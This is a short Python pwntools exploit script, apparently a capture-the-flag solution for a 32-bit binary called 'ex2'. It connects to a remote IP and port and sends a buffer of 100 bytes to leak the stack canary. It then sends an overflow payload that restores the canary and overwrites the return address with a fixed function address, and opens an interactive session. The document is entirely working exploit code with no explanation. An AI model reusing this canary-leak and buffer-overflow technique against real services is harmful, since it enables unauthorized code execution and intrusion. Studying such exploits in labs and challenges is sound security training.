from pwn import*

#p=process('./ex2')
p=remote('124.223.158.81', 28306)

payload=100*b'a'
p.sendline(payload)
p.recvuntil('a'*100)
canary=p.recv(4)
canary=canary.ljust(4,b'\x00')
canary=u32(canary)-0xa


payload=b'a'*100+p32(canary)+b'a'*8+p32(0x0804859B)+p32(0x0804859B)
p.sendline(payload)
p.interactive()


